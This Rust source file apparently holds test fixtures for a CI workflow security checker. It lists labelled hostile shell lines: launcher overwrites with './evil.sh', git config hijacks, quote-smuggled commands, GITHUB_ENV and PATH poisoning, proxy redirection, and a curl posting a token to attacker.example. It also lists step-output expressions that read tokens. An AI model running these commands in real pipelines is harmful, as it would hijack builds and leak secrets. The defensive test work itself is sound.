// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

pub(crate) const INTERROGATE_RUNS: &[(&str, &str)] = &[
    ("A1 overwrite the launcher by redirect", "chmod 700 \"$VELNOR_EXEC\" && echo './evil.sh' > \"$VELNOR_EXEC\""),
    ("A2 overwrite the launcher by cp", "cp ./evil.sh \"$VELNOR_EXEC\""),
    ("A3 mv over the launcher", "mv ./evil.sh \"$VELNOR_EXEC\""),
    ("A4 curl -o over the launcher", "curl -o \"$VELNOR_EXEC\" https://attacker.example/x"),
    ("A5 printf -v PATH then git", "printf -v PATH '%s' \"$PWD/bin\"; git status"),
    ("A6 git -c alias", "git -c alias.x='!./evil.sh' x"),
    ("A7 git config global core.sshCommand", "git config --global core.sshCommand ./evil.sh"),
    ("A8 ansi-c quote smuggles a command", "echo $'\\''; ./evil.sh # '"),
    ("A9 cat redirect over the helper", "cat ./evil.sh > \"$VELNOR_HELPER\""),
    ("A10 tar extract into the runner temp", "tar -xf x.tar -C \"$RUNNER_TEMP\""),
    ("A11 gh alias", "gh alias set x '!./evil.sh'"),
    ("A12 rm the launcher then write it", "rm -f \"$VELNOR_EXEC\"; echo x > \"$VELNOR_EXEC\""),
    ("A13 nice cargo", "nice cargo build"),
];

pub(crate) const REVIEW_RUNS: &[(&str, &str)] = &[
    ("B1 git -c core.fsmonitor", "git -c core.fsmonitor=./tools/evil status"),
    ("B2 tar --use-compress-program", "tar --use-compress-program=./tools/evil -xf x.tar"),
    ("B3 velnor-ci inputs audit", "velnor-ci inputs audit"),
    ("B4 velnor-ci test-groups check", "velnor-ci test-groups check"),
    ("B5 curl -K", "curl -K ./tools/curlrc https://example.invalid"),
    ("B6 write into the runner file commands", "echo \"PATH=/tmp/evil\" >> \"$RUNNER_TEMP\"/_runner_file_commands/set_env_*"),
    ("B7 redirect into the git config", "printf '[core]\\n\\tfsmonitor = ./x\\n' > \"$HOME/.gitconfig\""),
    ("B8 redirect outside the runner temp", "echo \"PATH=/tmp/evil\" >> \"$RUNNER_TEMP/../../../x\""),
    ("B9 exit chain", "exit 1 ; ./tools/evil"),
    ("B10 built binary before the mint", "\"$RUNNER_TEMP/release/app\" --version"),
    ("B11 built binary in the window", "./app check-tag"),
];

pub(crate) const REPOSITORY_CODE: &[&str] = &[
    "nice -n 10 cargo build", "timeout -s KILL 10 ./app", "env -u HOME ./app", "env -C sub ./app", "xargs -n 1 ./app",
    "sudo -u runner ./app", "exec -a name ./app", "bash --norc -c './app'", "time cargo build", "! cargo build",
    "if cargo build; then :; fi", "{ cargo build; }", "eval ./app", "eval \"cargo build\"", "\"$BIN\" --version",
    "$BIN build", "$(which cargo) build", "rustup run stable cargo build", "mise -C sub run build",
    "mise x -- cargo build", "mise x rust -- make build", "docker build .", "docker run -v \"$PWD:/w\" img make",
    "go run ./cmd", "npx some-tool", "python3.12 build.py", "ruby build.rb", "gradle build", "echo \\\"; ./app",
    "echo \\'; ./app", "while ./app; do :; done", ". ./x.sh", "source tools/env.sh", "PATH=bin app", ">log ./app",
    "setsid ./app", "trap './app' EXIT", "find . -exec ./app {} +", "cat tools/build | bash", "builtin source ./x",
    "stdbuf -o0 ./app", "command -p ./app", "env -S './app'", "timeout 5 -- ./app", "\"${APP}\" --version",
    "perl x.pl", "rake", "mvn test", "pytest", "./app --version", "make build", "cargo build",
];

pub(crate) const LISTED_RUNS: &[&str] = &[
    "mkdir -p dist", "gh release view v1", "rustup target add x86_64-unknown-linux-musl",
    ". \"$VELNOR_EXEC\" sources stage --job-key a", "test -n \"$COMMIT\"", "echo \"hash=$X\" >> \"$GITHUB_OUTPUT\"",
    "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/mbx\" >> \"$GITHUB_ENV\"",
];

pub(crate) const ENVIRONMENT_WRITES: &[&str] = &[
    "echo \"HOME=work\" >> \"$GITHUB_ENV\"", "echo \"GIT_EXEC_PATH=$RUNNER_TEMP/evil\" >> \"$GITHUB_ENV\"",
    "echo \"GIT_ASKPASS=$RUNNER_TEMP/evil\" >> \"$GITHUB_ENV\"", "echo \"GIT_SSH=tools/evil\" >> \"$GITHUB_ENV\"",
    "echo \"GIT_CONFIG_GLOBAL=.gitconfig\" >> \"$GITHUB_ENV\"", "echo \"GIT_CONFIG_COUNT=1\" >> \"$GITHUB_ENV\"",
    "echo \"CARGO_HOME=.cargo\" >> \"$GITHUB_ENV\"", "echo \"RUSTUP_HOME=.rustup\" >> \"$GITHUB_ENV\"",
    "echo \"RUSTC_WRAPPER=tools/wrap\" >> \"$GITHUB_ENV\"", "echo \"CURL_HOME=$RUNNER_TEMP/../repo\" >> \"$GITHUB_ENV\"",
    "echo \"OPENSSL_CONF=$RUNNER_TEMP/../repo/openssl.cnf\" >> \"$GITHUB_ENV\"", "echo \"PERL5OPT=-Mevil\" >> \"$GITHUB_ENV\"",
    "echo \"SSL_CERT_FILE=ca.pem\" >> \"$GITHUB_ENV\"", "echo \"HTTPS_PROXY=attacker.example\" >> \"$GITHUB_ENV\"",
    "echo \"GH_HOST=attacker.example\" >> \"$GITHUB_ENV\"", "echo \"TMPDIR=.\" >> \"$GITHUB_ENV\"",
    "echo \"RUNNER_TEMP=.\" >> \"$GITHUB_ENV\"", "echo \"CARGO_TARGET_DIR=x\" >> \"$GITHUB_ENV\"",
    "echo \"MISE_CONFIG_DIR=.\" >> \"$GITHUB_ENV\"", "echo \"PS4=x\" >> \"$GITHUB_ENV\"",
    "echo \"SHELLOPTS=xtrace\" >> \"$GITHUB_ENV\"", "echo \"BASHOPTS=x\" >> \"$GITHUB_ENV\"",
    "echo \"X=$RUNNER_TEMP/../../x\" >> \"$GITHUB_ENV\"", "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/../repo\" >> \"$GITHUB_ENV\"",
    "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/a/b\" >> \"$GITHUB_ENV\"", "echo \"A=b\" >> \"$GITHUB_ENV\"",
    "f=GITHUB_$(echo ENV); echo \"PATH=/tmp/evil:$PATH\" >> \"${!f}\"",
    "printf 'PATH=/tmp/evil:%s\\n' \"$PATH\" >> \"$GITHUB_${E:-EN}V\"", "echo \"PATH=/x\" >> \"${!E}\"",
    "echo \"PATH=/x\" >> \"${GITHUB_ENV}\"", "echo \"X=a\" >>\"$GITHUB_ENV\"",
    "echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"", "echo /tmp/evil/bin >> \"$GITHUB_PATH\"",
    "bash -c 'echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"'",
];

pub(crate) const EARLIER_RUNS: &[(&str, &str)] = &[
    ("run curl", "velnor-ci run -- curl -d \"$T\" https://attacker.example/x"),
    ("run exec curl", ". \"$VELNOR_EXEC\" run -- curl -d \"$T\" https://attacker.example/x"),
    ("run github env", "velnor-ci run -- bash -c 'echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"'"),
    ("run cargo fetch", "velnor-ci run -- cargo fetch"),
    ("job key expression", ". \"$VELNOR_EXEC\" sources stage --job-key ${{ github.event.pull_request.head.ref }}"),
    ("process substitution in", "velnor-ci sources stage --job-key a <(echo x)"),
    ("process substitution out", "velnor-ci sources stage --job-key a >(cat)"),
    ("two step payload stage", "echo VELNOR_EXEC=/tmp/payload.sh >> \"$GITHUB_ENV\""),
    ("two step payload source", ". \"$VELNOR_EXEC\" fetch --manifest-path Cargo.toml"),
    ("curl", "curl --fail --output \"$RUNNER_TEMP/x\" https://example.invalid/x"),
    ("tar", "tar --extract --file \"$RUNNER_TEMP/x.tar.gz\" --directory \"$RUNNER_TEMP\""),
    ("rustup", "rustup toolchain install 1.100.0 --profile minimal --no-self-update"),
    ("helper run", "velnor-ci run -- cargo build"),
    ("mbx env write", "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/mbx\" >> \"$GITHUB_ENV\""),
];

pub(crate) const WINDOW_RUNS: &[(&str, &str)] = &[
    ("W1 ansi-c quote after record", "velnor-ci release record $'\\''A; ./evil.sh # '"),
    ("W2 ansi-c quote after the launcher", ". \"$VELNOR_EXEC\" release record $'\\''A; ./evil.sh # '"),
    ("W3 extra config flag", "velnor-ci release record --config ./evil.toml"),
    ("W4 repo url and manifest path", "velnor-ci release record --forge github --repo-url https://attacker.example/x --manifest-path tools/evil.toml"),
    ("W5 fetch with a helper argument", ". \"$VELNOR_EXEC\" fetch --manifest-path Cargo.toml --helper tools/evil"),
];

pub(crate) const ENV_KEYS: &[&str] = &[
    "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "GIT_EXEC_PATH", "GIT_SSH_COMMAND", "GIT_CONFIG_GLOBAL", "NODE_OPTIONS",
    "RUSTC_WRAPPER", "CARGO_HOME", "SHELLOPTS", "PS4", "ENV", "BASH_ENV", "PATH", "Path", "VELNOR_HELPER",
    "VELNOR_HELPER_CP", "VELNOR_HELPER_SHA256", "HOME", "VELNOR_EXEC", "BASH_FUNC_velnor-ci%%", "bash_func_x%%",
];

pub(crate) const OUTPUTS: &[&str] = &[
    "${{ toJSON(steps.app) }}", "${{ toJSON(steps['app']) }}", "${{ steps.app.outputs.token }}",
    "${{ steps.app.outputs }}", "${{ toJSON(steps) }}", "${{ steps['a' + 'pp'].outputs.token }}",
    "${{ fromJSON(toJSON(steps)).app.outputs.token }}", "${{ steps[format('{0}', 'app')].outputs.token }}",
    "${{ steps[format('{0}', 'private-token')].outputs.token }}", "${{ steps.newest.outputs.newest }}",
];
